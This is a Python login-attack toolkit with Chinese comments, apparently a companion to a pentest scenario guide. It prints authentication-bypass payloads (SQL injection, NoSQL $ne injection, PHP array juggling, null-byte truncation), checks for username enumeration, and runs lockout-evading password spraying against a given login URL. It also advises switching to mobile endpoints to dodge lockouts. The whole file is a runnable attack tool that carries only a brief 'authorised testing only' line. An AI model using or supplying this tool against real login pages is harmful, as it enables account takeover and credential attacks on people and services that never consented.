#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""登录框测试工具箱（配套 web/login-testing-scenario.md）

功能：
  payloads  生成认证绕过/爆破用的参数篡改 payload（空密码、删字段、万能密码……）
  enum      用户枚举：对比两个用户名的响应差异（长度/关键字）
  spray     弱口令喷洒：每账号只试 N 次防锁死（urllib 实现，无需第三方库）

用法：
  python login_bypass_kit.py payloads
  python login_bypass_kit.py enum -u http://t/login -f username --exist admin --ghost asdfasdf
  python login_bypass_kit.py spray -u http://t/login -f username -g password -U admin,test -P 123456,admin

仅用于授权测试。
"""
import argparse
import urllib.request
import urllib.error
import urllib.parse
import sys

BYPASS_PAYLOADS = [
    ("空密码",        {"username": "admin", "password": ""},              "后端只在 password 非空时才校验"),
    ("删掉密码字段",  {"username": "admin"},                              "后端取到 null 绕过判断"),
    ("万能密码",      {"username": "admin' or 1=1-- ", "password": "x"}, "SQL 注入改 WHERE 条件"),
    ("数组混淆(PHP)", {"username": "admin", "password[]": "1"},           "弱类型：数组与字符串比较恒真"),
    ("加权限参数",    {"username": "admin", "password": "x", "admin": "true"}, "后端误用请求参数做权限判断"),
    ("JSON 类型混淆", {"username": "admin", "password": {"$ne": ""}},     "NoSQL 注入"),
    ("空字节截断",    {"username": "admin%00", "password": "x"},          "老系统字符串截断"),
]


def post_form(url: str, data: dict, timeout: int = 8):
    """POST 表单，返回 (状态码, 响应长度, 响应体前 300 字)。"""
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body, headers={
        "Content-Type": "application/x-www-form-urlencoded",
        "User-Agent": "Mozilla/5.0 Login-Kit",
    })
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            text = r.read().decode("utf-8", "replace")
            return r.status, len(text), text[:300]
    except urllib.error.HTTPError as e:
        text = e.read().decode("utf-8", "replace")
        return e.code, len(text), text[:300]
    except Exception as e:
        return 0, 0, str(e)


def cmd_payloads(_args):
    print("认证绕过 payload 清单（抓包手工改，或直接跑 enum/spray）：\n")
    for name, data, why in BYPASS_PAYLOADS:
        print(f"== {name}  （{why}）")
        print(f"   POST body: {urllib.parse.urlencode(data) if not isinstance(data.get('password'), dict) else data}\n")


def cmd_enum(args):
    """用户枚举：同一个接口，对比两个用户名的响应。"""
    print(f"[*] 用户枚举: exist={args.exist}  ghost={args.ghost}\n")
    results = {}
    for label, user in [("疑似存在", args.exist), ("随机用户", args.ghost)]:
        status, length, preview = post_form(args.url, {args.field: user, args.pass_field: "wrongpass"})
        results[label] = (status, length, preview)
        print(f"  {label}({user}) -> HTTP {status}  长度 {length}")
        print(f"    片段: {preview[:120]!r}\n")

    (s1, l1, p1), (s2, l2, p2) = results["疑似存在"], results["随机用户"]
    if abs(l1 - l2) > 10 or p1[:80] != p2[:80]:
        print("[+] 两个响应明显不同 → 存在用户枚举！")
        print("    看提示语差异：'密码错误' vs '用户不存在' 是最经典的判别点。")
    else:
        print("[-] 响应基本一致，可能做了统一提示（安全做法），换个参数/接口再试。")


def cmd_spray(args):
    """弱口令喷洒：每个账号最多试 per_user 个密码，避免触发锁定。"""
    users = args.users.split(",")
    passes = args.passwords.split(",")
    per_user = min(args.per_user, len(passes))
    print(f"[*] 喷洒 {len(users)} 个账号 × 每账号 {per_user} 个密码（防锁定模式）\n")

    baseline_status, baseline_len, _ = post_form(args.url, {args.user_field: "___none___", args.pass_field: "___none___"})
    print(f"    基线（不存在的账号）: HTTP {baseline_status}  长度 {baseline_len}\n")

    for user in users:
        for pwd in passes[:per_user]:
            status, length, preview = post_form(args.url, {args.user_field: user, args.pass_field: pwd})
            diff = "  ← 与基线不同！可能成功" if abs(length - baseline_len) > 30 else ""
            print(f"  {user}:{pwd}  -> HTTP {status}  长度 {length}{diff}")
            if diff:
                print(f"    片段: {preview[:120]!r}")
        print()
    print("[!] 提示：'与基线不同'只是线索，要人工看响应确认（跳转/欢迎语/token）。")
    print("    遇到锁定就换接口（App/手机登录常不锁）或降速。")


def main():
    ap = argparse.ArgumentParser(description="登录框测试工具箱（仅授权测试）")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("payloads", help="列出认证绕过 payload")
    p.set_defaults(func=cmd_payloads)

    p = sub.add_parser("enum", help="用户枚举")
    p.add_argument("-u", "--url", required=True)
    p.add_argument("-f", "--field", default="username")
    p.add_argument("--pass-field", default="password")
    p.add_argument("--exist", required=True, help="疑似存在的用户名")
    p.add_argument("--ghost", required=True, help="随机不存在的用户名")
    p.set_defaults(func=cmd_enum)

    p = sub.add_parser("spray", help="弱口令喷洒（防锁定）")
    p.add_argument("-u", "--url", required=True)
    p.add_argument("-f", "--user-field", default="username")
    p.add_argument("-g", "--pass-field", default="password")
    p.add_argument("-U", "--users", required=True, help="逗号分隔")
    p.add_argument("-P", "--passwords", required=True, help="逗号分隔")
    p.add_argument("--per-user", type=int, default=3, help="每账号最多试几个密码，默认 3")
    p.set_defaults(func=cmd_spray)

    args = ap.parse_args()
    args.func(args)


if __name__ == "__main__":
    main()
